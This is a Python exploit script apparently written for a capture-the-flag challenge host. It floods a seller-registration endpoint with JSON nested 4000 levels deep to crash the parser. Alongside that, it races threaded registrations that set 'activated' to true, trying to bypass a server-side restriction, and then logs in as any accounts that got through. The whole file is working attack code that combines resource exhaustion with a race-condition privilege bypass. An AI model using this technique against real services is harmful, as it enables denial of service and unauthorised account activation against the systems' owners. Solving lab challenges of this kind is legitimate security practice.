import requests, json, threading, random, string

BASE = "http://k23cb3ed9be5ca4145b79cab0f5dab33a.playat.flagyard.com"

def rand_name():
    return "r3_" + ''.join(random.choices(string.ascii_lowercase, k=8))

def crash_bomb():
    val = True
    for _ in range(4000):
        val = [val]
    uname = rand_name()
    body = json.dumps({"username": uname, "password": "p", "bio": "b", "activated": val})
    try:
        requests.post(f"{BASE}/register/seller", data=body, headers={"Content-Type":"application/json"}, timeout=15)
    except Exception:
        pass

targets = []
lock = threading.Lock()

def true_attempt():
    uname = rand_name()
    body = json.dumps({"username": uname, "password": "p", "bio": "b", "activated": True})
    try:
        r = requests.post(f"{BASE}/register/seller", data=body, headers={"Content-Type":"application/json"}, timeout=15)
        with lock:
            targets.append((uname, r.status_code, r.text[:60]))
    except Exception as e:
        with lock:
            targets.append((uname, "EXC", str(e)[:60]))

for round_i in range(6):
    threads = []
    for _ in range(5):
        threads.append(threading.Thread(target=crash_bomb))
    for _ in range(5):
        threads.append(threading.Thread(target=true_attempt))
    random.shuffle(threads)
    for t in threads: t.start()
    for t in threads: t.join()
    print(f"round {round_i} done")

print("=== results of true_attempt registrations ===")
succeeded = [t for t in targets if "cannot set" not in t[2].lower() and t[1] != "EXC"]
print(f"total true_attempts: {len(targets)}, non-rejected: {len(succeeded)}")
for t in targets:
    print(t)

print("=== checking logins for any that weren't explicitly rejected ===")
for uname, code, text in succeeded:
    r = requests.post(f"{BASE}/login/seller", json={"username": uname, "password": "p"}, timeout=15)
    print(uname, "->", r.status_code, r.text[:100])
